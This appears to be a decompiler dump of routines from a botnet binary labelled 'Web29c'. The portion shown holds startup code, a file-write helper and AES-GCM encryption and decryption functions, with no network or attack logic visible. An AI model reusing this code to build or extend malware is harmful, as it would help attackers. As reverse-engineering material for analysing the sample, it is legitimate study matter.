/*
 * Web29c Botnet — Core malware routines (uClibc stripped out)
 * Clean malware-only extraction (filtered out static libc/CRT boilerplate)
 * Functions: 105
 */

// ---------------------------------------------------------
// Function: entry @ 00008194
// ---------------------------------------------------------

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Removing unreachable block (ram,0x0004d698) */
/* WARNING: Restarted to delay deadcode elimination for space: stack */

void processEntry entry(undefined4 param_1,int param_2,undefined1 *param_3)

{
  code *pcVar1;
  code *pcVar2;
  undefined1 *puVar3;
  int iVar4;
  int iVar5;
  undefined4 *puVar6;
  undefined4 uVar7;
  int extraout_r1;
  uint *puVar8;
  uint *extraout_r2;
  code *pcVar9;
  uint uVar10;
  uint uVar11;
  int iVar12;
  int *piVar13;
  uint *puVar14;
  short extraout_r12;
  bool bVar15;
  undefined1 uVar16;
  undefined1 auStack_198 [264];
  undefined4 local_90;
  undefined4 local_8c;
  undefined1 auStack_80 [52];
  int local_4c;
  int local_24;
  int local_1c;
  int local_14;
  int local_c;
  undefined4 local_8;
  undefined4 local_4;
  
  pcVar2 = DAT_000081cc;
  pcVar1 = DAT_000081c8;
  local_8 = DAT_000081c4;
  iVar12 = iRam0004d6c0 + 0x4d340;
  uVar7 = *(undefined4 *)(iVar12 + iRam0004d6c4);
  puVar6 = (undefined4 *)(&stack0x00000008 + param_2 * 4);
  piVar13 = *(int **)(iVar12 + iRam0004d6c8);
  bVar15 = puVar6 == (undefined4 *)param_3;
  *piVar13 = (int)puVar6;
  if (bVar15) {
    puVar6 = &param_3;
  }
  *(undefined1 ***)uVar7 = &param_3;
  pcVar9 = pcVar2;
  if (bVar15) {
    pcVar9 = (code *)((int)puVar6 + param_2 * 4);
  }
  *(undefined4 *)(iVar12 + iRam0004d6cc) = param_1;
  if (bVar15) {
    *piVar13 = (int)pcVar9;
  }
  local_4 = param_1;
  FUN_00047be0(auStack_80,0,0x78);
  for (piVar13 = (int *)*piVar13; *piVar13 != 0; piVar13 = piVar13 + 1) {
  }
  for (puVar14 = (uint *)(piVar13 + 1); uVar10 = *puVar14, uVar10 != 0; puVar14 = puVar14 + 2) {
    if (uVar10 < 0xf) {
      thunk_FUN_0003cfdc(auStack_80 + uVar10 * 8,puVar14,8);
    }
  }
  FUN_00051a2c(auStack_80);
  FUN_0004d2c8();
  if (local_4c == 0) {
    local_4c = 0x1000;
  }
  **(int **)(iVar12 + iRam0004d6d0) = local_4c;
  if (local_24 == -1) {
    iVar4 = FUN_00041590();
    iVar5 = FUN_000414dc();
    if (iVar4 == iVar5) {
      iVar4 = FUN_0004e0c8();
      iVar5 = FUN_0004e0b4();
      if (iVar4 == iVar5) goto LAB_0004d440;
    }
  }
  else {
LAB_0004d440:
    if ((local_24 == -1) || ((local_24 == local_1c && (local_14 == local_c)))) goto LAB_0004d490;
  }
  uVar7 = uRam0004d6d4;
  FUN_0004d274(0,0x8000);
  FUN_0004d274(1,uVar7);
  FUN_0004d274(2,uVar7);
LAB_0004d490:
  puVar3 = param_3;
  *(undefined1 **)(iVar12 + iRam0004d6d8) = param_3;
  if (param_3 != (undefined1 *)0x0) {
    **(undefined4 **)(iVar12 + iRam0004d6dc) = param_3;
    iVar5 = FUN_000482ac(param_3,0x2f);
    piVar13 = *(int **)(iVar12 + iRam0004d6e0);
    iVar4 = iRam0004d6e0;
    if (iVar5 != 0) {
      iVar4 = iVar5 + 1;
    }
    *piVar13 = iVar5;
    if (iVar5 != 0) {
      *piVar13 = iVar4;
    }
    else {
      *piVar13 = (int)puVar3;
    }
  }
  iVar4 = DAT_0004d6e8 - DAT_0004d6e4;
  iVar5 = iVar12 + DAT_0004d6e4;
  *(undefined4 *)(iVar12 + DAT_0004d6ec) = local_8;
  for (uVar10 = 0; uVar10 < (uint)(iVar4 >> 2); uVar10 = uVar10 + 1) {
    (**(code **)(iVar5 + uVar10 * 4))();
  }
  if (pcVar2 != (code *)0x0) {
    (*pcVar2)();
  }
  iVar4 = DAT_0004d6f4 - DAT_0004d6f0;
  iVar5 = iVar12 + DAT_0004d6f0;
  for (uVar10 = 0; uVar10 < (uint)(iVar4 >> 2); uVar10 = uVar10 + 1) {
    (**(code **)(iVar5 + uVar10 * 4))();
  }
  if ((code *)(iVar12 + DAT_0004d6f8) != (code *)0x0) {
    puVar6 = (undefined4 *)(*(code *)(iVar12 + DAT_0004d6f8))();
    *puVar6 = 0;
  }
  if (*(code **)(iVar12 + DAT_0004d6fc) != (code *)0x0) {
    puVar6 = (undefined4 *)(**(code **)(iVar12 + DAT_0004d6fc))();
    *puVar6 = 0;
  }
  iVar4 = FUN_0004dee4(auStack_198);
  uVar16 = iVar4 == 0;
  if ((bool)uVar16) {
    iVar4 = thunk_EXT_FUN_ffff0fe0();
    local_90 = *(undefined4 *)(iVar4 + -0x410);
    puVar6 = *(undefined4 **)(iVar12 + iRam0004d6c8);
    local_8c = *(undefined4 *)(iVar4 + -0x414);
    *(undefined1 **)(iVar4 + -0x410) = auStack_198;
    uVar7 = (*pcVar1)(param_2,&param_3,*puVar6);
  }
  else {
    (**(code **)(iVar12 + DAT_0004d700))();
    puVar14 = *(uint **)(iVar12 + DAT_0004d704);
    do {
      uVar10 = *puVar14;
      iVar12 = uVar10 - 1;
      puVar8 = puVar14;
      do {
        uVar11 = *puVar8;
        bVar15 = uVar10 <= uVar11;
        if (uVar11 != uVar10) break;
        (*(code *)&SUB_ffff0fc0)(uVar10,iVar12);
        iVar12 = extraout_r1;
        puVar8 = extraout_r2;
        uVar11 = uVar10;
      } while (!bVar15);
    } while (uVar11 != uVar10);
    bVar15 = uVar11 != 1;
    if (bVar15) {
      software_interrupt(0);
    }
    uVar16 = !bVar15 && uVar11 == 1;
    uVar7 = 0;
  }
  FUN_0004bd6c(uVar7);
  if ((bool)uVar16) {
    sRam00000000 = -extraout_r12;
  }
                    /* WARNING: Bad instruction - Truncating control flow here */
  halt_baddata();
}

// ---------------------------------------------------------
// Function: FUN_000081d0 @ 000081d0
// ---------------------------------------------------------

undefined4 FUN_000081d0(int param_1,uint param_2)

{
  undefined4 uVar1;
  int iVar2;
  int iVar3;
  int *piVar4;
  uint uVar5;
  
  if ((param_1 == 0) || (iVar2 = FUN_0004cec0(DAT_00008274,0), iVar2 == -1)) {
    uVar1 = 0xffffffff;
  }
  else {
    if (param_2 != 0) {
      uVar5 = 0;
      do {
        iVar3 = FUN_0004cfe0(iVar2,param_1 + uVar5,param_2 - uVar5);
        if (iVar3 < 1) {
          if ((iVar3 == 0) || (piVar4 = (int *)FUN_00042ab8(), *piVar4 != 4)) {
            FUN_0004ce30(iVar2);
            return 0xffffffff;
          }
        }
        else {
          uVar5 = uVar5 + iVar3;
        }
      } while (uVar5 < param_2);
    }
    FUN_0004ce30(iVar2);
    uVar1 = 0;
  }
  return uVar1;
}

// ---------------------------------------------------------
// Function: FUN_00008278 @ 00008278
// ---------------------------------------------------------

void FUN_00008278(undefined4 param_1,int param_2)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  byte local_24;
  byte local_23;
  byte local_22;
  byte local_21;
  
  thunk_FUN_0003cfdc(param_2,param_1,0x20);
  param_2 = param_2 + 0x1c;
  uVar3 = 8;
  do {
    thunk_FUN_0003cfdc(&local_24,param_2,4);
    if ((uVar3 & 7) == 0) {
      uVar1 = (uint)local_23;
      uVar2 = (uint)local_21;
      local_21 = *(byte *)(DAT_0000839c + (uint)local_24);
      local_23 = *(byte *)(DAT_0000839c + (uint)local_22);
      local_22 = *(byte *)(DAT_0000839c + uVar2);
      local_24 = *(byte *)(DAT_00008398 + ((int)uVar3 >> 3)) ^ *(byte *)(DAT_0000839c + uVar1);
    }
    else if ((uVar3 & 7) == 4) {
      local_21 = *(byte *)(DAT_0000839c + (uint)local_21);
      local_24 = *(byte *)(DAT_0000839c + (uint)local_24);
      local_23 = *(byte *)(DAT_0000839c + (uint)local_23);
      local_22 = *(byte *)(DAT_0000839c + (uint)local_22);
    }
    uVar3 = uVar3 + 1;
    *(byte *)(param_2 + 4) = local_24 ^ *(byte *)(param_2 + -0x1c);
    *(byte *)(param_2 + 5) = local_23 ^ *(byte *)(param_2 + -0x1b);
    *(byte *)(param_2 + 6) = local_22 ^ *(byte *)(param_2 + -0x1a);
    *(byte *)(param_2 + 7) = local_21 ^ *(byte *)(param_2 + -0x19);
    param_2 = param_2 + 4;
  } while (uVar3 != 0x3c);
  return;
}

// ---------------------------------------------------------
// Function: FUN_000083a0 @ 000083a0
// ---------------------------------------------------------

void FUN_000083a0(int param_1,undefined4 param_2)

{
  byte bVar1;
  byte bVar2;
  int iVar3;
  int local_4c;
  byte local_48;
  byte local_47;
  byte local_46;
  byte local_45;
  byte local_44;
  byte local_43;
  byte local_42;
  byte local_41;
  byte local_40;
  byte local_3f;
  byte local_3e;
  byte local_3d;
  byte local_3c;
  byte local_3b;
  byte local_3a;
  byte local_39;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  
  local_38 = 0;
  local_34 = 0;
  local_30 = 0;
  local_2c = 0;
  thunk_FUN_0003cfdc(&local_48,param_2,0x10);
  local_4c = 0;
  do {
    iVar3 = local_4c + 7;
    if (-1 < local_4c) {
      iVar3 = local_4c;
    }
    if (((int)(uint)*(byte *)(param_1 + (iVar3 >> 3)) >> (7U - local_4c % 8 & 0xff) & 1U) != 0) {
      local_38._0_1_ = (byte)local_38 ^ local_48;
      local_38._1_1_ = local_38._1_1_ ^ local_47;
      local_38._2_1_ = local_38._2_1_ ^ local_46;
      local_34._0_1_ = (byte)local_34 ^ local_44;
      local_34._1_1_ = local_34._1_1_ ^ local_43;
      local_34._2_1_ = local_34._2_1_ ^ local_42;
      local_30._0_1_ = (byte)local_30 ^ local_40;
      local_30._1_1_ = local_30._1_1_ ^ local_3f;
      local_30._2_1_ = local_30._2_1_ ^ local_3e;
      local_38 = CONCAT13(local_38._3_1_ ^ local_45,CONCAT12(local_38._2_1_,(undefined2)local_38));
      local_34 = CONCAT13(local_34._3_1_ ^ local_41,CONCAT12(local_34._2_1_,(undefined2)local_34));
      local_30 = CONCAT13(local_30._3_1_ ^ local_3d,CONCAT12(local_30._2_1_,(undefined2)local_30));
      local_2c._0_1_ = (byte)local_2c ^ local_3c;
      local_2c._1_1_ = local_2c._1_1_ ^ local_3b;
      local_2c._2_1_ = local_2c._2_1_ ^ local_3a;
      local_2c = CONCAT13(local_2c._3_1_ ^ local_39,CONCAT12(local_2c._2_1_,(undefined2)local_2c));
    }
    bVar1 = local_3a >> 1 | local_3b << 7;
    bVar2 = local_39 >> 1 | local_3a << 7;
    local_3b = local_3b >> 1 | local_3c << 7;
    local_3c = local_3c >> 1 | local_3d << 7;
    local_3d = local_3d >> 1 | local_3e << 7;
    local_3e = local_3e >> 1 | local_3f << 7;
    local_3f = local_3f >> 1 | local_40 << 7;
    local_40 = local_40 >> 1 | local_41 << 7;
    local_41 = local_41 >> 1 | local_42 << 7;
    local_42 = local_42 >> 1 | local_43 << 7;
    local_43 = local_43 >> 1 | local_44 << 7;
    local_44 = local_44 >> 1 | local_45 << 7;
    local_45 = local_45 >> 1 | local_46 << 7;
    local_46 = local_46 >> 1 | local_47 << 7;
    local_47 = local_47 >> 1 | local_48 << 7;
    local_48 = local_48 >> 1;
    if ((local_39 & 1) != 0) {
      local_48 = local_48 ^ 0xe1;
    }
    local_4c = local_4c + 1;
    local_3a = bVar1;
    local_39 = bVar2;
  } while (local_4c != 0x80);
  thunk_FUN_0003cfdc(param_1,&local_38,0x10);
  return;
}

// ---------------------------------------------------------
// Function: FUN_00008844 @ 00008844
// ---------------------------------------------------------

void FUN_00008844(byte *param_1,undefined4 param_2,int param_3,uint param_4)

{
  uint uVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  
  if (param_4 < 0x10) {
    uVar4 = 0;
  }
  else {
    uVar2 = 0;
    uVar1 = 0x10;
    do {
      uVar4 = uVar1;
      *param_1 = *param_1 ^ *(byte *)(uVar2 + param_3);
      iVar3 = uVar2 + param_3;
      param_1[1] = param_1[1] ^ *(byte *)(iVar3 + 1);
      param_1[2] = param_1[2] ^ *(byte *)(iVar3 + 2);
      param_1[3] = param_1[3] ^ *(byte *)(iVar3 + 3);
      param_1[4] = param_1[4] ^ *(byte *)(iVar3 + 4);
      param_1[5] = param_1[5] ^ *(byte *)(iVar3 + 5);
      param_1[6] = param_1[6] ^ *(byte *)(iVar3 + 6);
      param_1[7] = param_1[7] ^ *(byte *)(iVar3 + 7);
      param_1[8] = param_1[8] ^ *(byte *)(iVar3 + 8);
      param_1[9] = param_1[9] ^ *(byte *)(iVar3 + 9);
      param_1[10] = param_1[10] ^ *(byte *)(iVar3 + 10);
      param_1[0xb] = param_1[0xb] ^ *(byte *)(iVar3 + 0xb);
      param_1[0xc] = param_1[0xc] ^ *(byte *)(iVar3 + 0xc);
      param_1[0xd] = param_1[0xd] ^ *(byte *)(iVar3 + 0xd);
      param_1[0xe] = param_1[0xe] ^ *(byte *)(iVar3 + 0xe);
      param_1[0xf] = param_1[0xf] ^ *(byte *)(iVar3 + 0xf);
      FUN_000083a0(param_1,param_2);
      uVar2 = uVar4;
      uVar1 = uVar4 + 0x10;
    } while (uVar4 + 0x10 <= param_4);
  }
  if (uVar4 < param_4) {
    local_2c = 0;
    local_38 = 0;
    local_34 = 0;
    local_30 = 0;
    thunk_FUN_0003cfdc(&local_38,param_3 + uVar4,param_4 - uVar4);
    param_1[1] = param_1[1] ^ local_38._1_1_;
    *param_1 = *param_1 ^ (byte)local_38;
    param_1[2] = param_1[2] ^ local_38._2_1_;
    param_1[3] = param_1[3] ^ local_38._3_1_;
    param_1[4] = param_1[4] ^ (byte)local_34;
    param_1[5] = param_1[5] ^ local_34._1_1_;
    param_1[6] = param_1[6] ^ local_34._2_1_;
    param_1[7] = param_1[7] ^ local_34._3_1_;
    param_1[8] = param_1[8] ^ (byte)local_30;
    param_1[9] = param_1[9] ^ local_30._1_1_;
    param_1[10] = param_1[10] ^ local_30._2_1_;
    param_1[0xb] = param_1[0xb] ^ (byte)((uint)local_30 >> 0x18);
    param_1[0xe] = param_1[0xe] ^ local_2c._2_1_;
    param_1[0xf] = param_1[0xf] ^ local_2c._3_1_;
    param_1[0xc] = param_1[0xc] ^ (byte)local_2c;
    param_1[0xd] = param_1[0xd] ^ local_2c._1_1_;
    FUN_000083a0(param_1,param_2);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00008b5c @ 00008b5c
// ---------------------------------------------------------

void FUN_00008b5c(byte *param_1,undefined4 param_2,undefined4 param_3)

{
  byte bVar1;
  byte bVar2;
  byte bVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  byte bVar10;
  byte bVar11;
  byte bVar12;
  byte bVar13;
  byte bVar14;
  byte bVar15;
  byte bVar16;
  byte bVar17;
  uint uVar18;
  byte bVar19;
  uint uVar20;
  byte bVar21;
  byte bVar22;
  byte bVar23;
  uint uVar24;
  byte bVar25;
  byte bVar26;
  byte bVar27;
  uint uVar28;
  byte bVar29;
  uint uVar30;
  byte bVar31;
  byte bVar32;
  byte bVar33;
  byte bVar34;
  byte bVar35;
  uint uVar36;
  byte *pbVar37;
  byte bVar38;
  byte bVar39;
  int local_9c;
  byte local_38;
  byte local_37;
  byte local_36;
  byte local_35;
  byte local_34;
  byte local_33;
  byte local_32;
  byte local_31;
  byte local_30;
  byte local_2f;
  byte local_2e;
  byte local_2d;
  byte local_2c;
  byte local_2b;
  byte local_2a;
  byte local_29;
  
  thunk_FUN_0003cfdc(&local_38,param_2,0x10);
  local_38 = local_38 ^ *param_1;
  local_37 = local_37 ^ param_1[1];
  local_36 = local_36 ^ param_1[2];
  local_35 = local_35 ^ param_1[3];
  local_34 = local_34 ^ param_1[4];
  local_33 = local_33 ^ param_1[5];
  local_32 = local_32 ^ param_1[6];
  local_31 = local_31 ^ param_1[7];
  local_30 = local_30 ^ param_1[8];
  local_2f = local_2f ^ param_1[9];
  local_2d = local_2d ^ param_1[0xb];
  local_2e = local_2e ^ param_1[10];
  local_2c = local_2c ^ param_1[0xc];
  local_2b = local_2b ^ param_1[0xd];
  local_2a = local_2a ^ param_1[0xe];
  local_29 = local_29 ^ param_1[0xf];
  local_9c = 1;
  pbVar37 = param_1;
  do {
    bVar1 = *(byte *)(DAT_00009970 + (uint)local_37);
    bVar2 = *(byte *)(DAT_00009970 + (uint)local_38);
    bVar3 = *(byte *)(DAT_00009970 + (uint)local_36);
    bVar4 = *(byte *)(DAT_00009970 + (uint)local_35);
    bVar5 = *(byte *)(DAT_00009970 + (uint)local_34);
    bVar6 = *(byte *)(DAT_00009970 + (uint)local_33);
    bVar7 = *(byte *)(DAT_00009970 + (uint)local_32);
    bVar8 = *(byte *)(DAT_00009970 + (uint)local_31);
    bVar9 = *(byte *)(DAT_00009970 + (uint)local_30);
    bVar10 = *(byte *)(DAT_00009970 + (uint)local_2f);
    bVar11 = *(byte *)(DAT_00009970 + (uint)local_2e);
    bVar12 = *(byte *)(DAT_00009970 + (uint)local_2d);
    bVar13 = *(byte *)(DAT_00009970 + (uint)local_2b);
    bVar14 = *(byte *)(DAT_00009970 + (uint)local_2a);
    bVar15 = *(byte *)(DAT_00009970 + (uint)local_29);
    bVar16 = *(byte *)(DAT_00009970 + (uint)local_2c);
    bVar25 = ((char)bVar2 >> 7) * -0x1b ^ bVar2 << 1;
    bVar21 = ((char)bVar6 >> 7) * -0x1b ^ bVar6 << 1;
    bVar31 = ((char)bVar11 >> 7) * -0x1b ^ bVar11 << 1;
    bVar39 = ((char)bVar5 >> 7) * -0x1b ^ bVar5 << 1;
    bVar32 = ((char)bVar10 >> 7) * -0x1b ^ bVar10 << 1;
    bVar33 = ((char)bVar14 >> 7) * -0x1b ^ bVar14 << 1;
    bVar27 = ((char)bVar9 >> 7) * -0x1b ^ bVar9 << 1;
    bVar35 = ((char)bVar13 >> 7) * -0x1b ^ bVar13 << 1;
    bVar34 = ((char)bVar3 >> 7) * -0x1b ^ bVar3 << 1;
    bVar29 = ((char)bVar16 >> 7) * -0x1b ^ bVar16 << 1;
    bVar22 = ((char)bVar1 >> 7) * -0x1b ^ bVar1 << 1;
    bVar23 = ((char)bVar7 >> 7) * -0x1b ^ bVar7 << 1;
    bVar26 = ((char)bVar15 >> 7) * -0x1b ^ bVar15 << 1;
    bVar19 = ((char)bVar4 >> 7) * -0x1b ^ bVar4 << 1;
    bVar17 = ((char)bVar8 >> 7) * -0x1b ^ bVar8 << 1;
    bVar38 = ((char)bVar12 >> 7) * -0x1b ^ bVar12 << 1;
    local_38 = bVar21 ^ bVar25 ^ bVar11 ^ bVar6 ^ bVar15 ^ pbVar37[0x10];
    local_37 = bVar31 ^ bVar21 ^ bVar2 ^ bVar11 ^ bVar15 ^ pbVar37[0x11];
    local_36 = bVar26 ^ bVar31 ^ bVar2 ^ bVar6 ^ bVar15 ^ pbVar37[0x12];
    local_35 = bVar26 ^ bVar25 ^ bVar11 ^ bVar6 ^ bVar2 ^ pbVar37[0x13];
    local_34 = bVar32 ^ bVar39 ^ bVar14 ^ bVar10 ^ bVar4 ^ pbVar37[0x14];
    local_33 = bVar33 ^ bVar32 ^ bVar5 ^ bVar14 ^ bVar4 ^ pbVar37[0x15];
    local_32 = bVar19 ^ bVar33 ^ bVar5 ^ bVar10 ^ bVar4 ^ pbVar37[0x16];
    local_31 = bVar19 ^ bVar39 ^ bVar14 ^ bVar10 ^ bVar5 ^ pbVar37[0x17];
    local_30 = bVar35 ^ bVar27 ^ bVar3 ^ bVar13 ^ bVar8 ^ pbVar37[0x18];
    local_2f = bVar34 ^ bVar35 ^ bVar9 ^ bVar3 ^ bVar8 ^ pbVar37[0x19];
    local_2d = bVar17 ^ bVar27 ^ bVar3 ^ bVar13 ^ bVar9 ^ pbVar37[0x1b];
    local_2e = bVar17 ^ bVar34 ^ bVar9 ^ bVar13 ^ bVar8 ^ pbVar37[0x1a];
    local_2c = bVar22 ^ bVar29 ^ bVar7 ^ bVar1 ^ bVar12 ^ pbVar37[0x1c];
    local_9c = local_9c + 1;
    local_2b = bVar23 ^ bVar22 ^ bVar16 ^ bVar7 ^ bVar12 ^ pbVar37[0x1d];
    local_2a = bVar38 ^ bVar23 ^ bVar16 ^ bVar1 ^ bVar12 ^ pbVar37[0x1e];
    local_29 = bVar38 ^ bVar29 ^ bVar7 ^ bVar1 ^ bVar16 ^ pbVar37[0x1f];
    pbVar37 = pbVar37 + 0x10;
  } while (local_9c != 0xe);
  uVar24 = (uint)local_37;
  uVar20 = (uint)local_36;
  uVar18 = (uint)local_35;
  uVar28 = (uint)local_32;
  uVar30 = (uint)local_31;
  uVar36 = (uint)local_2d;
  local_37 = *(byte *)(DAT_00009970 + (uint)local_33) ^ param_1[0xe1];
  local_36 = *(byte *)(DAT_00009970 + (uint)local_2e) ^ param_1[0xe2];
  local_35 = *(byte *)(DAT_00009970 + (uint)local_29) ^ param_1[0xe3];
  local_38 = *(byte *)(DAT_00009970 + (uint)local_38) ^ param_1[0xe0];
  local_34 = *(byte *)(DAT_00009970 + (uint)local_34) ^ param_1[0xe4];
  local_32 = *(byte *)(DAT_00009970 + (uint)local_2a) ^ param_1[0xe6];
  local_33 = *(byte *)(DAT_00009970 + (uint)local_2f) ^ param_1[0xe5];
  local_31 = *(byte *)(DAT_00009970 + uVar18) ^ param_1[0xe7];
  local_2f = *(byte *)(DAT_00009970 + (uint)local_2b) ^ param_1[0xe9];
  local_30 = *(byte *)(DAT_00009970 + (uint)local_30) ^ param_1[0xe8];
  local_2e = *(byte *)(DAT_00009970 + uVar20) ^ param_1[0xea];
  local_2d = *(byte *)(DAT_00009970 + uVar30) ^ param_1[0xeb];
  local_2c = *(byte *)(DAT_00009970 + (uint)local_2c) ^ param_1[0xec];
  local_2b = *(byte *)(DAT_00009970 + uVar24) ^ param_1[0xed];
  local_2a = *(byte *)(DAT_00009970 + uVar28) ^ param_1[0xee];
  local_29 = *(byte *)(DAT_00009970 + uVar36) ^ param_1[0xef];
  thunk_FUN_0003cfdc(param_3,&local_38,0x10);
  return;
}

// ---------------------------------------------------------
// Function: FUN_00009974 @ 00009974
// ---------------------------------------------------------

void FUN_00009974(undefined4 param_1,int param_2,int param_3)

{
  undefined1 auStack_100 [240];
  
  FUN_00008278(param_1,auStack_100);
  FUN_00008b5c(auStack_100,param_2,param_3);
  FUN_00008b5c(auStack_100,param_2 + 0x10,param_3 + 0x10);
  return;
}

// ---------------------------------------------------------
// Function: FUN_000099bc @ 000099bc
// ---------------------------------------------------------

void FUN_000099bc(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
                 int param_5,undefined4 param_6,int param_7,byte *param_8)

{
  int iVar1;
  int iVar2;
  undefined1 local_c8;
  undefined1 local_c0;
  undefined1 local_b8;
  byte local_b0;
  byte local_a8;
  undefined1 local_60;
  undefined1 local_58;
  undefined1 local_57;
  undefined1 local_56;
  byte local_55;
  undefined1 local_54;
  undefined1 local_53;
  undefined1 local_52;
  undefined1 local_51;
  undefined1 local_50;
  undefined1 local_4f;
  undefined1 local_4e;
  byte local_4d;
  undefined1 local_4c;
  undefined1 local_4b;
  undefined1 local_4a;
  undefined1 local_49;
  byte local_48;
  byte local_47;
  byte local_46;
  byte local_45;
  byte local_44;
  byte local_43;
  byte local_42;
  byte local_41;
  byte local_40;
  byte local_3f;
  byte local_3e;
  byte local_3d;
  byte local_3c;
  byte local_3b;
  byte local_3a;
  byte local_39;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  
  local_38 = 0;
  local_34 = 0;
  local_30 = 0;
  local_2c = 0;
  FUN_00008844(&local_38,param_2,param_4,param_5);
  FUN_00008844(&local_38,param_2,param_6,param_7);
  iVar1 = param_7 << 3;
  iVar2 = param_5 << 3;
  local_4b = (undefined1)((uint)iVar1 >> 0x10);
  local_58 = 0;
  local_50 = 0;
  local_57 = 0;
  local_4f = 0;
  local_56 = 0;
  local_4e = 0;
  local_a8 = (byte)((uint)param_5 >> 0x1d);
  local_55 = local_a8;
  local_b0 = (byte)((uint)param_7 >> 0x1d);
  local_4d = local_b0;
  local_b8 = (undefined1)((uint)iVar2 >> 0x18);
  local_54 = local_b8;
  local_c0 = (undefined1)((uint)iVar1 >> 0x18);
  local_4c = local_c0;
  local_4a = (undefined1)((uint)iVar1 >> 8);
  local_c8 = (undefined1)((uint)iVar2 >> 0x10);
  local_60 = (undefined1)iVar2;
  local_53 = local_c8;
  local_52 = (undefined1)((uint)iVar2 >> 8);
  local_51 = local_60;
  local_49 = (undefined1)iVar1;
  FUN_00008844(&local_38,param_2,&local_58);
  FUN_00008b5c(param_1,param_3,&local_48);
  *param_8 = local_48 ^ (byte)local_38;
  param_8[1] = local_47 ^ local_38._1_1_;
  param_8[2] = local_46 ^ local_38._2_1_;
  param_8[3] = local_45 ^ local_38._3_1_;
  param_8[4] = local_44 ^ (byte)local_34;
  param_8[5] = local_43 ^ local_34._1_1_;
  param_8[6] = local_42 ^ local_34._2_1_;
  param_8[7] = local_41 ^ local_34._3_1_;
  param_8[8] = local_40 ^ (byte)local_30;
  param_8[9] = local_3f ^ local_30._1_1_;
  param_8[10] = local_3e ^ local_30._2_1_;
  param_8[0xb] = local_3d ^ local_30._3_1_;
  param_8[0xf] = local_39 ^ local_2c._3_1_;
  param_8[0xc] = local_3c ^ (byte)local_2c;
  param_8[0xd] = local_3b ^ local_2c._1_1_;
  param_8[0xe] = local_3a ^ local_2c._2_1_;
  return;
}

// ---------------------------------------------------------
// Function: FUN_00009d18 @ 00009d18
// ---------------------------------------------------------

undefined4
FUN_00009d18(int param_1,int param_2,int param_3,int param_4,int param_5,uint param_6,char *param_7,
            int param_8)

{
  uint uVar1;
  uint uVar2;
  char cVar3;
  char cVar4;
  uint uVar5;
  undefined1 auStack_160 [240];
  byte local_70 [16];
  undefined4 local_60;
  undefined4 uStack_5c;
  undefined4 uStack_58;
  undefined4 local_54;
  char local_50;
  char local_4f;
  char local_4e;
  char local_4d;
  char local_4c;
  char local_4b;
  char local_4a;
  char local_49;
  char local_48;
  char local_47;
  char local_46;
  char local_45;
  char local_44;
  char local_43;
  char local_42;
  char local_41;
  undefined4 local_40;
  undefined4 uStack_3c;
  undefined4 uStack_38;
  uint local_34;
  int local_30;
  int local_2c;
  int local_28;
  int local_24;
  
  if (((param_2 != 0 && param_1 != 0) && (param_7 != (char *)0x0)) &&
     ((param_6 == 0 || (param_8 != 0 && param_5 != 0)))) {
    local_30 = param_4;
    if (param_4 != 0) {
      local_30 = 1;
    }
    if (param_3 != 0) {
      local_30 = 0;
    }
    if (local_30 == 0) {
      local_2c = local_30;
      local_28 = local_30;
      local_24 = local_30;
      FUN_00008278(param_1,auStack_160);
      FUN_00008b5c(auStack_160,&local_30,&local_30);
      thunk_FUN_0003cfdc(&local_40,param_2,0xc);
      local_34 = 0x1000000;
      FUN_000099bc(auStack_160,&local_30,&local_40,param_3,param_4,param_5,param_6,&local_50);
      if (((((((((((((((param_7[2] == local_4e && param_7[1] == local_4f) && param_7[3] == local_4d)
                     && param_7[4] == local_4c) && param_7[5] == local_4b) && param_7[6] == local_4a
                   ) && param_7[7] == local_49) && *param_7 == local_50) && param_7[8] == local_48)
               && param_7[9] == local_47) && param_7[10] == local_46) && param_7[0xb] == local_45)
            && param_7[0xc] == local_44) && param_7[0xd] == local_43) && param_7[0xe] == local_42)
          && param_7[0xf] == local_41) {
        local_60 = local_40;
        uStack_5c = uStack_3c;
        uStack_58 = uStack_38;
        local_54 = local_34;
        if (param_6 != 0) {
          uVar5 = 0;
          do {
            uVar1 = local_54;
            cVar3 = local_54._3_1_ + '\x01';
            uVar2 = param_6 - uVar5;
            if (0xf < uVar2) {
              uVar2 = 0x10;
            }
            local_54 = CONCAT13(cVar3,(uint3)local_54);
            if (cVar3 == '\0') {
              local_54._2_1_ = SUB41(uVar1,2);
              cVar3 = local_54._2_1_ + '\x01';
              local_54._0_2_ = (ushort)uVar1;
              local_54._0_3_ = CONCAT12(cVar3,(ushort)local_54);
              local_54 = (uint)(uint3)local_54;
              if (cVar3 == '\0') {
                local_54._1_1_ = SUB41(uVar1,1);
                cVar4 = local_54._1_1_ + '\x01';
                local_54._0_1_ = (char)uVar1;
                cVar3 = (char)local_54;
                local_54._0_2_ = CONCAT11(cVar4,(char)local_54);
                local_54 = (uint)(ushort)local_54;
                if (cVar4 == '\0') {
                  local_54 = (uint)(byte)(cVar3 + 1);
                }
              }
            }
            FUN_00008b5c(auStack_160,&local_60,local_70);
            if (uVar2 != 0) {
              uVar1 = 0;
              do {
                *(byte *)(uVar1 + param_8 + uVar5) =
                     local_70[uVar1] ^ *(byte *)(uVar1 + param_5 + uVar5);
                uVar1 = uVar1 + 1;
              } while (uVar1 != uVar2);
            }
            uVar5 = uVar5 + uVar2;
          } while (uVar5 < param_6);
        }
        return 0;
      }
    }
  }
  return 0xffffffff;
}

// ---------------------------------------------------------
// Function: FUN_0000a028 @ 0000a028
// ---------------------------------------------------------

undefined4
FUN_0000a028(int param_1,int param_2,int param_3,int param_4,int param_5,uint param_6,int param_7,
            int param_8)

{
  uint uVar1;
  int iVar2;
  char cVar3;
  uint uVar4;
  uint uVar5;
  undefined1 auStack_158 [240];
  byte local_68 [16];
  undefined4 local_58 [3];
  char acStack_4c [4];
  undefined4 local_48;
  undefined4 uStack_44;
  undefined4 uStack_40;
  undefined4 local_3c;
  int local_38;
  int local_34;
  int local_30;
  int local_2c;
  
  if ((param_2 != 0 && param_1 != 0) && (param_8 != 0 && param_7 != 0)) {
    uVar5 = param_6;
